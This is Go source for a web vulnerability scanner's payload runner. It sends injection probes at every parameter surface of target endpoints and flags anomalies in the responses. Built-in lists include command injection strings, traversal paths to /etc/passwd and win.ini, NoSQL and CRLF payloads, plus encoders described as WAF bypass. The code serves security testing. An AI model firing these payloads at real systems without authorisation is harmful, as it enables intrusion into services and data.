package webvuln

import (
	"context"
	"encoding/base64"
	"net/url"
	"strconv"
	"strings"
	"sync"

	"the_almighty/internal/httpengine"
	"the_almighty/internal/logger"
	"the_almighty/internal/types"
)

// Custom payload engine — a Burp-Intruder-style runner. It fires user-supplied
// and/or built-in payload libraries at EVERY injection surface (query/path/
// header/form/json) and flags anomalies: the payload reflected in the response,
// a known error signature, or a server 5xx the baseline didn't produce.

// builtinPayloadSets are named libraries selectable by the caller.
func builtinPayloadSets() map[string][]string {
	lfi := make([]string, 0, len(lfiPayloads))
	for _, p := range lfiPayloads {
		lfi = append(lfi, p.payload)
	}
	ssti := make([]string, 0, len(sstiProbes))
	for _, p := range sstiProbes {
		ssti = append(ssti, p.payload)
	}
	return map[string][]string{
		"xss":       xssPayloads,
		"sqli":      sqliErrorPayloads,
		"lfi":       lfi,
		"ssti":      ssti,
		"ssrf":      ssrfParamPayloads,
		"cmdi":      {";id", "|id", "`id`", "$(id)", ";sleep 5", "& whoami"},
		"nosqli":    {`'`, `"`, `{"$gt":""}`, `{"$ne":null}`, `' || '1'=='1`, `[$ne]`},
		"traversal": {"../../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "....//....//etc/passwd"},
		"crlf":      {"%0d%0aSet-Cookie:injected=1", "%0aSet-Cookie:x=1", "\r\nX-Injected: 1"},
	}
}

// payloadEncoders transform a payload for WAF-bypass coverage.
var payloadEncoders = map[string]func(string) string{
	"url":        url.QueryEscape,
	"double-url": func(s string) string { return url.QueryEscape(url.QueryEscape(s)) },
	"base64":     func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) },
	"html": func(s string) string {
		r := strings.NewReplacer("<", "&lt;", ">", "&gt;", "\"", "&quot;", "'", "&#39;")
		return r.Replace(s)
	},
}

// gatherPayloads merges custom payloads with the requested built-in sets.
func gatherPayloads(custom, sets []string) []string {
	seen := map[string]bool{}
	var out []string
	add := func(p string) {
		if p != "" && !seen[p] && !isDestructive(p) {
			seen[p] = true
			out = append(out, p)
		}
	}
	for _, p := range custom {
		add(p)
	}
	lib := builtinPayloadSets()
	for _, name := range sets {
		for _, p := range lib[strings.ToLower(strings.TrimSpace(name))] {
			add(p)
		}
	}
	return out
}

// expandEncodings adds encoded variants of every payload for the given encoders.
func expandEncodings(payloads, encodings []string) []string {
	if len(encodings) == 0 {
		return payloads
	}
	seen := map[string]bool{}
	var out []string
	add := func(p string) {
		if p != "" && !seen[p] {
			seen[p] = true
			out = append(out, p)
		}
	}
	for _, p := range payloads {
		add(p)
		for _, enc := range encodings {
			if fn, ok := payloadEncoders[strings.ToLower(strings.TrimSpace(enc))]; ok {
				add(fn(p))
			}
		}
	}
	return out
}

// RunPayloads fires the assembled payloads at every injection surface of every
// endpoint and returns anomaly findings. custom = user payloads, sets = built-in
// library names, encodings = optional transforms applied to each payload.
func RunPayloads(ctx context.Context, endpoints, custom, sets, encodings []string) []types.Finding {
	payloads := expandEncodings(gatherPayloads(custom, sets), encodings)
	if len(payloads) == 0 {
		return nil
	}
	logger.Info("payloads: firing %d payloads across all surfaces of %d endpoints", len(payloads), len(endpoints))

	var baselines sync.Map // endpoint -> int (status)
	baselineStatus := func(ctx context.Context, endpoint string) int {
		if v, ok := baselines.Load(endpoint); ok {
			return v.(int)
		}
		st := 0
		if r := wvReq(ctx, "GET", endpoint, "", ""); r != nil {
			st = r.Status
		}
		baselines.Store(endpoint, st)
		return st
	}

	var findings []types.Finding
	var mu sync.Mutex
	scanInjectable(ctx, endpoints, func(ctx context.Context, endpoint string, pt injPoint) {
		base := baselineStatus(ctx, endpoint)
		for _, pl := range payloads {
			resp, err := sendInjected(ctx, endpoint, pt, pl)
			if err != nil || resp == nil {
				continue
			}
			signal, evidence := payloadSignal(resp, pl, base)
			if signal == "" {
				continue
			}
			mu.Lock()
			findings = append(findings, types.Finding{
				Type:  "custom_payload",
				Value: endpoint,
				Meta: map[string]any{
					"parameter": pt.Name,
					"surface":   pt.Surface,
					"payload":   pl,
					"signal":    signal,
					"evidence":  evidence,
					"note":      "payload produced an anomaly — verify manually",
				},
			})
			mu.Unlock()
			logger.Info("payloads: %s anomaly at %s %s=%s", signal, endpoint, pt.Surface, pt.Name)
			return // one finding per injection point keeps the noise down
		}
	})
	return findings
}

// payloadSignal classifies a response: reflection > error-signature > 5xx.
func payloadSignal(resp *httpengine.Response, payload string, baseStatus int) (string, string) {
	body := string(resp.Body)
	if len(payload) >= 4 && strings.Contains(body, payload) {
		return "reflected", truncate(payload, 80)
	}
	low := strings.ToLower(body)
	for _, sig := range sqliErrorSignatures {
		if strings.Contains(low, sig) {
			return "error-signature", sig
		}
	}
	for _, sig := range nosqliErrorSignatures {
		if strings.Contains(low, sig) {
			return "error-signature", sig
		}
	}
	if resp.Status >= 500 && baseStatus < 500 {
		return "server-error", "HTTP " + strconv.Itoa(resp.Status)
	}
	return "", ""
}
